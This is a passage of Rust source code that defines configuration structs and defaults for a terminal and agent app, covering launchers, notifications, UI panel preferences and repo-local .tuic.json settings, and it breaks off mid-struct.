    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Uses GitHub PR event streams for visible repositories with preview access.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) github_pr_event_streams: bool,
}

/// A user-defined launcher for the "Open in" menu. The executable is spawned
/// with `args`, each of which may contain `{path}`/`{file}`/`{line}`/`{column}`
/// placeholders (expanded in `agent::open_in_custom`). No icon field — custom
/// launchers share a single generic icon in the UI.
#[derive(Serialize, Deserialize, Clone, Debug, Default, schemars::JsonSchema)]
pub(crate) struct CustomLauncher {
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates id for the current owner.","operations":["get"],"confirmationClass":"ordinary"}))]
    pub(crate) id: String,
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates name for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) name: String,
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"execution_authority"}))]
    pub(crate) executable: String,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) args: Vec<String>,
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates enabled for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) enabled: bool,
    /// Optional platform filter: "macos" | "windows" | "linux". None = all.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates platform for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("enum" = ["macos","windows","linux",null]))]
    pub(crate) platform: Option<String>,
}

fn default_language() -> String {
    "en".to_string()
}

fn default_vapid_subject() -> String {
    "mailto:noreply@tuicommander.com".to_string()
}

fn is_false(value: &bool) -> bool {
    !*value
}

fn default_update_channel() -> String {
    default_update_channel_for_version(env!("CARGO_PKG_VERSION")).to_string()
}

fn default_update_channel_for_version(version: &str) -> &'static str {
    if version.contains("-beta.") && !version.contains("-nightly.") {
        "beta"
    } else {
        "stable"
    }
}

/// 30 days. The cookie slides on every authenticated request, so this is the
/// longest a device may sit unused before it must log in again.
fn default_session_token_duration_secs() -> u64 {
    2_592_000
}

/// The default before it became 30 days. A config still holding exactly this value
/// was written by the old default and is moved to the new one on load.
const LEGACY_SESSION_TOKEN_DURATION_SECS: u64 = 86_400;

fn default_index_strategy() -> String {
    "active_and_switch".to_string()
}

/// Keep a smaller set of content indices resident. Evicted indices reload from
/// snapshots on their next use. Saved budgets are not changed.
fn default_index_memory_budget_mb() -> usize {
    256
}

fn default_standby_timeout() -> u16 {
    5
}

fn default_bell_style() -> String {
    "visual".to_string()
}

fn default_issue_filter() -> String {
    "assigned".to_string()
}

fn default_cursor_style() -> String {
    "bar".to_string()
}

fn default_terminal_renderer() -> String {
    "webgl".to_string()
}

/// The audit records every MCP call: off in release builds, on while developing.
pub(crate) const RELEASE_MCP_CALL_AUDIT_ENABLED: bool = false;

fn default_mcp_call_audit_enabled() -> bool {
    if cfg!(debug_assertions) {
        true
    } else {
        RELEASE_MCP_CALL_AUDIT_ENABLED
    }
}

fn default_mcp_port() -> u16 {
    3845
}

fn default_font_size() -> u16 {
    13
}

fn default_attachment_max_bytes() -> u64 {
    25 * 1024 * 1024
}

fn default_attachment_retention_days() -> u32 {
    7
}

fn default_font_weight() -> u16 {
    400
}

fn default_max_tab_name_length() -> u32 {
    25
}

fn default_remote_port() -> u16 {
    9876
}

impl Default for AppConfig {
    fn default() -> Self {
        Self {
            config_recovery: None,
            scrollback_reflow_migrated: true,
            session_duration_migrated: true,
            shell: None,
            font_family: "JetBrains Mono".to_string(),
            font_size: 14,
            font_weight: default_font_weight(),
            theme: "commander".to_string(),
            mcp_server_enabled: true,
            mcp_work_item_writes: false,
            plugin_http_destinations: Vec::new(),
            mcp_call_audit_enabled: default_mcp_call_audit_enabled(),
            mcp_usage_rollup_enabled: true,
            mcp_port: default_mcp_port(),
            mcp_config_installed: false,
            ide: String::new(),
            ego_executable: String::new(),
            ego_profile: String::new(),
            ai_chat_master_prompt: String::new(),
            ai_chat_workspace: String::new(),
            ai_chat_sessions: HashMap::new(),
            ai_chat_peer_ids: HashMap::new(),
            ai_chat_launches: HashMap::new(),
            ai_chat_message_reactions: HashMap::new(),
            default_font_size: 13,
            attachment_max_bytes: default_attachment_max_bytes(),
            attachment_retention_days: default_attachment_retention_days(),
            retention: RetentionConfig::default(),
            services: ServicesConfig::default(),
            confirm_before_quit: true,
            close_behavior: Default::default(),
            background: Default::default(),
            confirm_before_closing_tab: true,
            max_tab_name_length: default_max_tab_name_length(),
            split_tab_mode: SplitTabMode::default(),
            tab_ordering_mode: TabOrderingMode::default(),
            tab_cycling_all_types: false,
            tab_tree_enabled: false,
            chat_mute_intermediate_text: true,
            auto_show_pr_popover: true,
            pr_hide_drafts: false,
            pr_hide_conflicting: false,
            pr_hide_ci_failing: false,
            prevent_sleep_when_busy: false,
            auto_update_enabled: true,
            auto_update_plugins_enabled: true,
            defer_update_relaunch: true,
            eager_resume_after_update: true,
            language: default_language(),
            disabled_plugin_ids: Vec::new(),
            disabled_custom_mods: Vec::new(),
            update_channel: default_update_channel(),
            beta_channel_migrated: true,
            disabled_agents: Vec::new(),
            disabled_mcp_agents: Vec::new(),
            mcp_capabilities: Default::default(),
            settings_mcp_enabled: false,
            intent_tab_title: true,
            suggest_followups: true,
            progress_tracking: true,
            copy_on_select: true,
            osc52_clipboard: true,
            show_last_prompt: true,
            bell_style: default_bell_style(),
            global_hotkey: None,
            collapse_tools: false,
            issue_filter: default_issue_filter(),
            experimental_features_enabled: false,
            scrollback_reflow: true,
            cursor_style: default_cursor_style(),
            terminal_renderer: default_terminal_renderer(),
            show_block_timestamps: true,
            show_scrollbar_marks: true,
            block_folding_enabled: true,
            index_strategy: default_index_strategy(),
            index_memory_budget_mb: default_index_memory_budget_mb(),
            standby_timeout_minutes: default_standby_timeout(),
            custom_launchers: Vec::new(),
            inline_blame_enabled: true,
            github_use_gh_cli: true,
            github_pr_event_streams: false,
        }
    }
}

// ---------------------------------------------------------------------------
// NotificationConfig
// ---------------------------------------------------------------------------

#[derive(Clone, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct NotificationSounds {
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates question for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) question: bool,
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates error for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) error: bool,
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates completion for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) completion: bool,
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates warning for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) warning: bool,
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates info for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) info: bool,
    /// Buzzer an agent can raise over MCP when it needs the user back.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates attention for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) attention: bool,
}

impl Default for NotificationSounds {
    fn default() -> Self {
        Self {
            question: true,
            error: true,
            completion: true,
            warning: true,
            info: true,
            attention: true,
        }
    }
}

/// Local WAV or Ogg Vorbis file per notification type, played instead of the
/// built-in tone on desktop. `None` keeps the built-in tone, which is also the
/// fallback when the file cannot be read.
#[derive(Clone, Default, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct NotificationSoundFiles {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Sets the question sound file for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) question: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Sets the error sound file for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) error: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Sets the completion sound file for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) completion: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Sets the warning sound file for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) warning: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Sets the info sound file for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) info: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Sets the attention sound file for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) attention: Option<String>,
}

#[derive(Clone, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct NotificationConfig {
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates enabled for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) enabled: bool,
    #[serde(default = "default_volume")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Sets notification playback volume between zero and one.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(range(min = 0.0, max = 1.0))]
    pub(crate) volume: f64,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates sounds for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) sounds: NotificationSounds,
    /// Desktop only: browser and mobile clients keep the built-in tones.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Sets the sound files for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) sound_files: NotificationSoundFiles,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Updates audio device for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("x-choice-resolver" = "audio_outputs"))]
    pub(crate) audio_device: Option<String>,
    /// Mute sounds and native notices for parented sessions; retain the legacy
    /// completion-chime mute for unparented MCP/HTTP-created sessions. Activity,
    /// bell entries and urgent cards are unaffected.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates silence remote completions for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) silence_remote_completions: bool,
    /// Mirror every toast into the toolbar bell, so a message that auto-dismissed
    /// while the user looked elsewhere is still readable afterwards. Off means
    /// toasts stay transient — they appear, they fade, they leave no trace.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates toasts in bell for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) toasts_in_bell: bool,
    /// OS notification when a PR becomes ready, fails CI, gets changes requested
    /// or is merged. The bell alone is invisible while another app has focus.
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates pr native notifications for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) pr_native_notifications: bool,
}

fn default_true() -> bool {
    true
}

fn default_volume() -> f64 {
    0.5
}

impl Default for NotificationConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            volume: 0.5,
            sounds: NotificationSounds::default(),
            sound_files: NotificationSoundFiles::default(),
            audio_device: None,
            silence_remote_completions: true,
            toasts_in_bell: true,
            pr_native_notifications: true,
        }
    }
}

// ---------------------------------------------------------------------------
// UIPrefsConfig — sidebar, panel sizes, settings nav width
// ---------------------------------------------------------------------------

#[derive(Clone, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct UIPrefsConfig {
    #[serde(default = "default_true")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates sidebar visible for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) sidebar_visible: bool,
    #[serde(default = "default_sidebar_width")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates sidebar width for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(range(min = 300, max = 500))]
    pub(crate) sidebar_width: u32,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates diff panel visible for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) diff_panel_visible: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates markdown panel visible for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) markdown_panel_visible: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates notes panel visible for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) notes_panel_visible: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates file browser panel visible for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) file_browser_panel_visible: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates plan panel visible for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) plan_panel_visible: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates git panel visible for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) git_panel_visible: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates outline panel visible for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) outline_panel_visible: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates references panel visible for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) references_panel_visible: bool,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates ai chat panel visible for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) ai_chat_panel_visible: bool,
    /// File browser listing: "flat" or "tree".
    #[serde(default = "default_file_browser_view_mode")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates file browser view mode for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("enum" = ["flat","tree"]))]
    pub(crate) file_browser_view_mode: String,
    /// Sidebar layout: "auto" (rich for a short list or a finger), "compact" or "rich".
    #[serde(default = "default_sidebar_density")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates sidebar density for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("enum" = ["auto","compact","rich"]))]
    pub(crate) sidebar_density: String,
    /// Appearance used by the mobile PWA; independent of the desktop terminal theme.
    #[serde(default = "default_mobile_theme")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates mobile theme for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) mobile_theme: String,
    #[serde(default = "default_panel_width")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates diff panel width for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) diff_panel_width: u32,
    #[serde(default = "default_panel_width")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates markdown panel width for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) markdown_panel_width: u32,
    #[serde(default = "default_notes_panel_width")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates notes panel width for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) notes_panel_width: u32,
    #[serde(default = "default_plan_panel_width")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates plan panel width for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) plan_panel_width: u32,
    #[serde(default = "default_git_panel_width")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates git panel width for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) git_panel_width: u32,
    #[serde(default = "default_settings_nav_width")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates settings nav width for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) settings_nav_width: u32,
    /// Settings "expert mode": when on, every control is visible regardless of
    /// its default/modified state. Off by default — a control at its default
    /// value stays hidden until switched on or until the value changes.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates settings expert mode for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) settings_expert_mode: bool,
    /// Diff viewer mode: "split" (side-by-side) or "unified" (inline).
    #[serde(default = "default_diff_view_mode")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates diff view mode for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    #[schemars(extend("enum" = ["split","unified"]))]
    pub(crate) diff_view_mode: String,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates detached panels for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) detached_panels: std::collections::HashMap<String, String>,
    /// Collapsed state of the GitHub panel sections, keyed by section id
    /// (`my-prs`, `prs`, `issues`). Absent key = the section's own default.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates github section collapsed for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) github_section_collapsed: std::collections::HashMap<String, bool>,
    /// JSON-encoded Tasks view intent keyed by repository/provider/account; no result pages.
    /// String leaves keep provider-specific query values compatible with the settings catalogue.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Remembers Tasks source, view and query per repository and account.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) tasks_view_preferences: std::collections::HashMap<String, String>,
    /// Width in px of a resizable list/detail split, keyed by split id
    /// (`tasks-detail`, `stories-detail`, `workflow-inspector`). Absent = the split's default.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Remembers the width of resizable split panes.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) split_widths: std::collections::HashMap<String, u32>,
}

fn default_diff_view_mode() -> String {
    "split".to_string()
}

fn default_file_browser_view_mode() -> String {
    "tree".to_string()
}

fn default_sidebar_density() -> String {
    "auto".to_string()
}

fn default_mobile_theme() -> String {
    "commander".to_string()
}

impl Default for UIPrefsConfig {
    fn default() -> Self {
        Self {
            sidebar_visible: true,
            sidebar_width: default_sidebar_width(),
            diff_panel_visible: false,
            markdown_panel_visible: false,
            notes_panel_visible: false,
            file_browser_panel_visible: false,
            plan_panel_visible: false,
            git_panel_visible: false,
            outline_panel_visible: false,
            references_panel_visible: false,
            ai_chat_panel_visible: false,
            file_browser_view_mode: default_file_browser_view_mode(),
            sidebar_density: default_sidebar_density(),
            mobile_theme: default_mobile_theme(),
            diff_panel_width: default_panel_width(),
            markdown_panel_width: default_panel_width(),
            notes_panel_width: default_notes_panel_width(),
            plan_panel_width: default_plan_panel_width(),
            git_panel_width: default_git_panel_width(),
            settings_nav_width: default_settings_nav_width(),
            settings_expert_mode: false,
            diff_view_mode: default_diff_view_mode(),
            detached_panels: std::collections::HashMap::new(),
            github_section_collapsed: std::collections::HashMap::new(),
            tasks_view_preferences: std::collections::HashMap::new(),
            split_widths: std::collections::HashMap::new(),
        }
    }
}

fn default_sidebar_width() -> u32 {
    300
}
fn default_panel_width() -> u32 {
    400
}
fn default_notes_panel_width() -> u32 {
    350
}
fn default_plan_panel_width() -> u32 {
    350
}
fn default_git_panel_width() -> u32 {
    380
}
fn default_settings_nav_width() -> u32 {
    232
}

pub(crate) fn deserialize_ai_chat_master_prompt<'de, D>(deserializer: D) -> Result<String, D::Error>
where
    D: serde::Deserializer<'de>,
{
    let value = String::deserialize(deserializer)?;
    crate::acp::validate_master_prompt(&value).map_err(serde::de::Error::custom)?;
    Ok(value)
}

// ---------------------------------------------------------------------------
// RepoLocalConfig — team-shareable settings loaded from .tuic.json in repo root
// ---------------------------------------------------------------------------

/// Settings loaded from `.tuic.json` at the repository root.
/// These are team-shareable (committed to the repo) and override global defaults
/// but are overridden by per-repo app settings.
#[derive(Clone, Debug, Default, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct RepoLocalConfig {
    /// Selected by the repository, bounded by the machine ego profile over ACP.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"next_session","effect":"Used when the next session or process starts; existing sessions retain their launch configuration.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) ego_profile: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates base branch for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) base_branch: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates copy ignored files for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) copy_ignored_files: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates copy untracked files for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) copy_untracked_files: Option<bool>,
    // Script fields (setup_script, run_script, archive_script) intentionally
    // omitted — executing repo-committed scripts without TOFU prompt is unsafe.
    // Re-add when trust-on-first-use confirmation is implemented.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates worktree storage for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) worktree_storage: Option<WorktreeStorage>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates delete branch on remove for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) delete_branch_on_remove: Option<bool>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto archive merged for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_archive_merged: Option<bool>,
    /// Days in the archive before cleanup; 0 disables deletion.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Deletes eligible archived worktrees on repository refresh; 0 is Off.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) archive_retention_days: Option<u32>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates orphan cleanup for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) orphan_cleanup: Option<OrphanCleanup>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates pr merge strategy for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) pr_merge_strategy: Option<MergeStrategy>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates after merge for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) after_merge: Option<WorktreeAfterMerge>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto delete on pr close for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_delete_on_pr_close: Option<AutoDeleteOnPrClose>,
    /// Allowlist of upstream MCP server names relevant to this repo (None = all)
    #[serde(default, skip_serializing_if = "Option::is_none")]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates mcp upstreams for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) mcp_upstreams: Option<Vec<String>>,
}

const REPO_LOCAL_CONFIG_FILE: &str = ".tuic.json";

/// Load `.tuic.json` from a repository root.
/// Returns `None` if the file doesn't exist or is malformed.
pub(crate) fn load_repo_local_config_from_path(
    repo_path: &std::path::Path,
) -> Option<RepoLocalConfig> {
    let path = repo_path.join(REPO_LOCAL_CONFIG_FILE);
    match std::fs::read_to_string(&path) {
        Ok(contents) => match serde_json::from_str::<RepoLocalConfig>(&contents) {
            Ok(config) => Some(config),
            Err(e) => {
                tracing::warn!(path = %path.display(), "Malformed config: {e}");
                None
            }
        },
        Err(_) => None,
    }
}

// ---------------------------------------------------------------------------
// RepoSettingsMap — per-repo settings keyed by repo path
// ---------------------------------------------------------------------------

#[derive(Clone, Default, Serialize, Deserialize, schemars::JsonSchema)]
pub(crate) struct RepoSettingsEntry {
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Updates path for the current owner.","operations":["get"],"confirmationClass":"ordinary"}))]
    pub(crate) path: String,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates display name for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) display_name: String,
    /// null = inherit from global repo defaults
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates base branch for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) base_branch: Option<String>,
    /// null = inherit from global repo defaults
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates copy ignored files for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) copy_ignored_files: Option<bool>,
    /// null = inherit from global repo defaults
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates copy untracked files for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) copy_untracked_files: Option<bool>,
    /// null = inherit from global repo defaults
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Updates setup script for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) setup_script: Option<String>,
    /// null = inherit from global repo defaults
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Updates run script for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) run_script: Option<String>,
    /// null = inherit from global repo defaults
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"private","apply":"live","effect":"Updates archive script for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) archive_script: Option<String>,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates color for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) color: String,
    // -- Worktree settings (null = inherit from global) --
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates worktree storage for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) worktree_storage: Option<WorktreeStorage>,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates prompt on create for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) prompt_on_create: Option<bool>,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates delete branch on remove for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) delete_branch_on_remove: Option<bool>,
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Updates auto archive merged for the current owner.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) auto_archive_merged: Option<bool>,
    /// Days in the archive before cleanup; 0 disables deletion.
    #[serde(default)]
    #[schemars(extend("x-setting" = {"sensitivity":"public","apply":"live","effect":"Deletes eligible archived worktrees on repository refresh; 0 is Off.","operations":["get","set"],"confirmationClass":"ordinary"}))]
    pub(crate) archive_retention_days: Option<u32>,
    #[serde(default)]
